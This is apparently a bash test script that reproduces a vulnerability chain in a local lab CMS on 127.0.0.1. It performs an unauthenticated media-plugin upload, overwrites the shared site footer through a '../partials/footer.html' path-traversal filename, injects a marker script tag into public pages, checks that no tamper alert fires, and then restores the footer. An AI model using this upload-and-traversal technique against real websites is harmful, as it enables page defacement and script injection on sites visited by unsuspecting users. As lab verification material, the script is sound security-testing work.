#!/usr/bin/env bash
# Reproduce the vulnerable structure of the main branch (127.0.0.1 only, fictional data).
# Every check must match exactly; any mismatch exits with status 1.
set -euo pipefail

cd "$(dirname "$0")/.."
PUB_URL="http://127.0.0.1:${LAB_PORT:-24460}"
EDITOR_KEY="${LAB_CMS_EDITOR_KEY:-lab_editor_demo_key_change_me}"
NONCE="$(python3 -c 'import secrets; print(secrets.token_hex(6))')"
FOOTER_FILE="/srv/site/partials/footer.html"

TMP_DIR="$(mktemp -d)"
INJECTED=0
cleanup() {
  if [[ "$INJECTED" -eq 1 ]]; then
    # Put the original shared footer back through the same hole so a second run starts clean.
    curl -s -o /dev/null -m 10 -X PUT --data-binary "@${TMP_DIR}/footer_orig.html" \
      "${PUB_URL}/cms/plugins/media/upload?name=..%2Fpartials%2Ffooter.html" || \
      echo "WARN: could not restore the footer; run docker compose down -v" >&2
  fi
  rm -rf "$TMP_DIR"
}
trap cleanup EXIT

fail() {
  echo "FAIL: $*" >&2
  exit 1
}

# req METHOD URL OUTFILE AUTH DATAFILE  (AUTH / DATAFILE = "-" for none). Prints the HTTP status.
req() {
  if [[ $# -ne 5 ]]; then
    fail "req() needs 5 arguments, got $#"
  fi
  local args=(-s -D "${3}.hdr" -o "$3" -w '%{http_code}' -m 10 -X "$1")
  if [[ "$4" != "-" ]]; then
    args+=(-H "Authorization: Bearer $4")
  fi
  if [[ "$5" != "-" ]]; then
    args+=(-H "Content-Type: application/octet-stream" --data-binary "@$5")
  fi
  curl "${args[@]}" "$2" || true
}

expect_code() {
  if [[ $# -ne 3 ]]; then
    fail "expect_code() needs 3 arguments, got $#"
  fi
  if [[ "$1" != "$2" ]]; then
    fail "$3: expected HTTP $2, got $1"
  fi
}

urlenc() {
  python3 -c 'import sys, urllib.parse; print(urllib.parse.quote(sys.argv[1], safe=""))' "$1"
}

# A tiny valid PNG (built on the fly; no binary blobs in the repository).
make_png() {
  python3 - "$1" <<'PY'
import struct, sys, zlib
def chunk(t, d):
    return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d) & 0xFFFFFFFF)
png = b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0)) \
    + chunk(b"IDAT", zlib.compress(b"\x00\xff\xff\xff")) + chunk(b"IEND", b"")
open(sys.argv[1], "wb").write(png)
PY
}

has_text() { # has_text FILE TEXT
  grep -qF -- "$2" "$1"
}

header_value() { # header_value HDRFILE NAME -> value (lowercase name match)
  python3 - "$1" "$2" <<'PY'
import sys
name = sys.argv[2].lower()
for line in open(sys.argv[1], encoding="latin-1"):
    k, sep, v = line.partition(":")
    if sep and k.strip().lower() == name:
        print(v.strip())
        break
PY
}

echo "=== [0] Waiting for ${PUB_URL}/ready (jusnity-lab-d191-cms) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${PUB_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-lab-d191-cms" and d.get("db")=="ok" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  fail "jusnity-lab-d191-cms did not become ready on ${PUB_URL}"
fi

echo "=== [1] Known plugin flaw: the media upload accepts files without the editor key ==="
make_png "$TMP_DIR/r1.png"
name1="lab-r1-${NONCE}.png"
code="$(req PUT "${PUB_URL}/cms/plugins/media/upload?name=${name1}" "$TMP_DIR/r1.json" - "$TMP_DIR/r1.png")"
expect_code "$code" 201 "unauthenticated upload through the public entrance"
code="$(req GET "${PUB_URL}/uploads/${name1}" "$TMP_DIR/r1_get.bin" - -)"
expect_code "$code" 200 "GET the unauthenticated upload"
cmp -s "$TMP_DIR/r1.png" "$TMP_DIR/r1_get.bin" || fail "uploaded bytes differ"
# Contrast: the core admin screen does check the key; only the plugin forgot it.
code="$(req GET "${PUB_URL}/cms/admin/pages" "$TMP_DIR/r1_admin.json" - -)"
expect_code "$code" 401 "core admin screen without the key"
code="$(req GET "${PUB_URL}/cms/admin/components" "$TMP_DIR/r1_comp.json" "$EDITOR_KEY" -)"
expect_code "$code" 200 "component list with the editor key"
python3 - "$TMP_DIR/r1_comp.json" <<'PY'
import json, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
v = [p.get("version") for p in d.get("plugins", []) if p.get("name") == "lab_media"]
if v != ["1.0.3"]:
    sys.exit(f"FAIL: expected lab_media 1.0.3, got {v}")
PY
echo "PASS [1]: lab_media 1.0.3 stored an upload without any key (the core admin screen returns 401; the fix 1.0.4 is not applied)."

echo "=== [2] The placed file rewrites a public page (shared footer via ../) and HTML files are served as pages ==="
docker compose exec -T cms cat "$FOOTER_FILE" > "$TMP_DIR/footer_orig.html"
has_text "$TMP_DIR/footer_orig.html" 'data-lab-page="footer-partial"' || fail "could not read the original footer"
cp "$TMP_DIR/footer_orig.html" "$TMP_DIR/footer_bad.html"
# The injected part is only a marker and a variable (it does not navigate anywhere).
printf '<script>/* LAB-INJECTED-%s */ var labRedirectTarget = "https://redirect.example.invalid/lab";</script>\n' "$NONCE" >> "$TMP_DIR/footer_bad.html"
INJECTED=1
code="$(req PUT "${PUB_URL}/cms/plugins/media/upload?name=$(urlenc ../partials/footer.html)" "$TMP_DIR/r2.json" - "$TMP_DIR/footer_bad.html")"
expect_code "$code" 201 "unauthenticated upload named ../partials/footer.html"
for page in / /news; do
  code="$(req GET "${PUB_URL}${page}" "$TMP_DIR/r2_page.html" - -)"
  expect_code "$code" 200 "GET ${page} after the footer was replaced"
  has_text "$TMP_DIR/r2_page.html" "LAB-INJECTED-${NONCE}" || fail "${page} does not carry the injected code"
done
printf '<!doctype html><title>lab</title><p>LAB-PLACED-%s</p>\n' "$NONCE" > "$TMP_DIR/r2_placed.html"
name2="lab-r2-${NONCE}.html"
code="$(req PUT "${PUB_URL}/cms/plugins/media/upload?name=${name2}" "$TMP_DIR/r2b.json" - "$TMP_DIR/r2_placed.html")"
expect_code "$code" 201 "unauthenticated upload of an .html file"
code="$(req GET "${PUB_URL}/uploads/${name2}" "$TMP_DIR/r2b_get.html" - -)"
expect_code "$code" 200 "GET the placed .html file"
ctype="$(header_value "$TMP_DIR/r2b_get.html.hdr" content-type)"
case "$ctype" in
  text/html*) ;;
  *) fail "placed .html was served as '${ctype}', expected text/html" ;;
esac
has_text "$TMP_DIR/r2b_get.html" "LAB-PLACED-${NONCE}" || fail "placed .html content not served"
echo "PASS [2]: '../partials/footer.html' replaced the shared footer, so / and /news carry the injected code; a placed .html is served as text/html."

echo "=== [3] No tamper detection: the changed pages keep being served and nothing is recorded ==="
code="$(req GET "${PUB_URL}/" "$TMP_DIR/r3.html" - -)"
expect_code "$code" 200 "GET / while tampered"
has_text "$TMP_DIR/r3.html" "LAB-INJECTED-${NONCE}" || fail "/ no longer carries the injected code"
alerts="$(docker compose exec -T db psql -U postgres -d lab_cms -q -t -A -v ON_ERROR_STOP=1 -c 'SELECT count(*) FROM security_alerts')"
if [[ "$alerts" != "0" ]]; then
  fail "security_alerts: expected 0 rows, got '${alerts}'"
fi
echo "PASS [3]: the tampered page is served with 200 and security_alerts stays at 0 rows."

echo "=== [4] The public entrance forwards the CMS management and upload paths ==="
code="$(req GET "${PUB_URL}/cms/admin/pages" "$TMP_DIR/r4.json" "$EDITOR_KEY" -)"
expect_code "$code" 200 "management screen through the public entrance"
code="$(req GET "${PUB_URL}/?q=$(urlenc ../../lab-probe)" "$TMP_DIR/r4_q.html" - -)"
expect_code "$code" 200 "public page with a ../ query string"
echo "PASS [4]: /cms/admin/* and /cms/plugins/* (used in [1] and [2]) are reachable from the public entrance, and nothing filters suspicious requests."

# Restore the footer now (the trap also does this on failure).
code="$(req PUT "${PUB_URL}/cms/plugins/media/upload?name=$(urlenc ../partials/footer.html)" "$TMP_DIR/restore.json" - "$TMP_DIR/footer_orig.html")"
expect_code "$code" 201 "restore the original footer"
INJECTED=0
code="$(req GET "${PUB_URL}/" "$TMP_DIR/r_final.html" - -)"
expect_code "$code" 200 "GET / after restore"
if has_text "$TMP_DIR/r_final.html" "LAB-INJECTED-${NONCE}"; then
  fail "the footer was not restored"
fi

echo "ALL REPRODUCTION CHECKS PASSED"
